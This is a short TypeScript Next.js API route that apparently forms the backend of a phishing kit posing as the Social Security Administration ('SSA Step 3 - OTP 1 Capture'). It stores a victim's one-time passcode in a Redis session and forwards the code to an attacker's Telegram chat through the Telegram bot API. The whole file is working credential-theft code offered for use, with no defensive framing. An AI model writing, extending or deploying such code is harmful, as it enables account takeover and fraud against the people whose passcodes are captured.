import { NextResponse } from 'next/server';
import Redis from 'ioredis';

const redis = new Redis(process.env.REDIS_URL || '');

export async function POST(request: Request) {
  try {
    const { sessionId, otp1 } = await request.json();

    if (!sessionId || !otp1) {
      return NextResponse.json({ success: false, error: 'Missing required fields' }, { status: 400 });
    }

    const sessionRaw = await redis.get(`session:${sessionId}`);
    if (!sessionRaw) {
      return NextResponse.json({ success: false, error: 'Session expired' }, { status: 400 });
    }

    const session = JSON.parse(sessionRaw);
    session.otp1 = otp1;
    session.step = 3;

    await redis.set(`session:${sessionId}`, JSON.stringify(session));

    // Telegram Notification
    const botToken = process.env.TELEGRAM_BOT_TOKEN;
    const chatId = process.env.TELEGRAM_CHAT_ID;

    if (botToken && chatId) {
      const message = `📱 **SSA Step 3 - OTP 1 Capture**\n\n🔢 **Code:** ${otp1}`;
      await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chat_id: chatId, text: message, parse_mode: 'Markdown' }),
      });
    }

    return NextResponse.json({ success: true });
  } catch (error) {
    console.error('API Error on step3:', error);
    return NextResponse.json({ success: false, error: 'Server error' }, { status: 500 });
  }
}
